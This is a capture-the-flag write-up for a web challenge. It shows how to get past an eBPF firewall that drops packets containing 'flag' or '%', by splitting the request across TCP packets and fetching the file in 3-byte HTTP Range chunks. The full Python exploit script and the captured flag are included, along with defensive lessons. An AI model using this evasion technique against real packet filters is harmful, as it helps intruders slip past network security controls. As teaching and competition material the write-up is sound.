# Firewall Writeup

**Category:** Web
**Points:** 500
**Flag:** `uoftctf{f1rew4l1_Is_nOT_par7icu11rLy_R0bust_I_bl4m3_3bpf}`

## The Challenge

We're given a simple premise: "Free flag at /flag.html" with a server URL. Sounds easy, right? Let's just curl it!

```bash
$ curl http://35.227.38.232:5000/flag.html
```

...and nothing. The connection just hangs and eventually dies. But hitting the root path works fine:

```bash
$ curl http://35.227.38.232:5000/
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <title>Hello World!</title>
</head>
<body>
  <h1>Hello World!</h1>
</body>
</html>
```

So the server is up, but something's blocking our request to `/flag.html`. Time to look at the source code they gave us.

## Understanding the Firewall

The challenge includes a `firewall.c` file - it's an eBPF (extended Berkeley Packet Filter) program. Think of eBPF as a way to run tiny programs inside the Linux kernel that can inspect and filter network packets before they even reach your application.

Here's what this firewall does:

```c
static const char blocked_kw[KW_LEN] = "flag";
static const char blocked_char = '%';
```

It blocks any TCP packet that contains:
1. The string `"flag"` (exactly 4 characters, case-sensitive)
2. The `%` character (bye-bye URL encoding tricks)

And from `entrypoint.sh`, we see it's attached to **both directions**:

```bash
tc filter add dev eth0 ingress bpf da obj /src/firewall.o sec tc/ingress
tc filter add dev eth0 egress bpf da obj /src/firewall.o sec tc/ingress
```

So when we request `/flag.html`, our HTTP request contains the word "flag", and the firewall drops it. Even if we could somehow get the request through, the response contains the flag (which has "flag" in it), so that would get dropped too.

## The Key Insight

Here's the thing about packet filters: they work on **individual packets**, not the full TCP stream. TCP is a stream protocol - your browser might send "Hello World" but the kernel could split that into two packets: "Hello " and "World". The receiving end reassembles them, but the firewall only sees each packet in isolation.

So if we can split our request so that `"flag"` is broken across two packets, the firewall won't see the complete word in either one!

## Bypass #1: Getting the Request Through

We need to send our HTTP request in pieces. Python's socket library with `TCP_NODELAY` (which disables Nagle's algorithm) lets us force small packets:

```python
import socket
import time

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
sock.connect(("35.227.38.232", 5000))

# Split "flag" across packets: "fla" in one, "g" in the next
part1 = b"GET /fla"
part2 = b"g.html HTTP/1.1\r\nHost: 35.227.38.232:5000\r\nConnection: close\r\n\r\n"

sock.send(part1)
time.sleep(0.05)  # Small delay to ensure separate packets
sock.send(part2)
```

This works! We get a `200 OK` response... but no body. The response headers come through, but the actual HTML with the flag is blocked on the way back.

## Bypass #2: Getting the Response Through

The response body contains the flag, so it gets blocked by the egress filter. We need to receive it in small chunks too.

Enter **HTTP Range requests**. This is a feature where you can ask for specific byte ranges of a file:

```
GET /flag.html HTTP/1.1
Range: bytes=0-2
```

This asks for just bytes 0, 1, and 2 of the file. If we request 3 bytes at a time (less than the 4-character "flag"), the word can never appear in a single response packet!

## The Full Exploit

```python
#!/usr/bin/env python3
import socket
import time

HOST = "35.227.38.232"
PORT = 5000

def send_request(request):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    sock.settimeout(5)
    sock.connect((HOST, PORT))

    # Split request around "flag" to bypass ingress filter
    idx = request.find(b"flag")
    if idx != -1:
        part1 = request[:idx+2]  # "...fla"
        part2 = request[idx+2:]  # "g..."
        sock.send(part1)
        time.sleep(0.05)
        sock.send(part2)
    else:
        sock.send(request)

    response = b""
    try:
        while True:
            data = sock.recv(4096)
            if not data:
                break
            response += data
    except socket.timeout:
        pass

    sock.close()
    return response

# Fetch the file 3 bytes at a time
content_length = 213
chunk_size = 3
content = bytearray(content_length)

for start in range(0, content_length, chunk_size):
    end = min(start + chunk_size - 1, content_length - 1)
    request = f"GET /flag.html HTTP/1.1\r\nHost: {HOST}:{PORT}\r\nRange: bytes={start}-{end}\r\nConnection: close\r\n\r\n".encode()

    response = send_request(request)

    if b"\r\n\r\n" in response:
        headers, body = response.split(b"\r\n\r\n", 1)
        if b"206" in headers[:50]:  # 206 = Partial Content
            content[start:start+len(body)] = body

print(bytes(content).decode())
```

Running this, we slowly piece together the response 3 bytes at a time:

```
[*] Requesting bytes 0-2 OK
[*] Requesting bytes 3-5 OK
[*] Requesting bytes 6-8 OK
...
[*] Requesting bytes 210-212 OK

<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <title>Flag!</title>
</head>
<body>
  <h1>Here is your free flag: uoftctf{f1rew4l1_Is_nOT_par7icu11rLy_R0bust_I_bl4m3_3bpf}</h1>
</body>
</html>
```

## Lessons Learned

1. **Packet-level filters have blind spots.** They can't see data that spans multiple packets. This is why stateful inspection and application-layer firewalls exist.

2. **eBPF is powerful but has limitations.** It's great for high-performance filtering, but reassembling TCP streams in BPF is complex and expensive.

3. **HTTP Range requests are neat.** They're meant for resuming downloads, but here we used them to exfiltrate data past a keyword filter.

4. **Defense in depth matters.** If the application itself also checked for the word "flag" in requests, this bypass wouldn't work. Relying on a single layer of filtering is risky.

The flag literally tells us the lesson: `f1rew4l1_Is_nOT_par7icu11rLy_R0bust_I_bl4m3_3bpf` - "firewall is not particularly robust, I blame eBPF" 😄
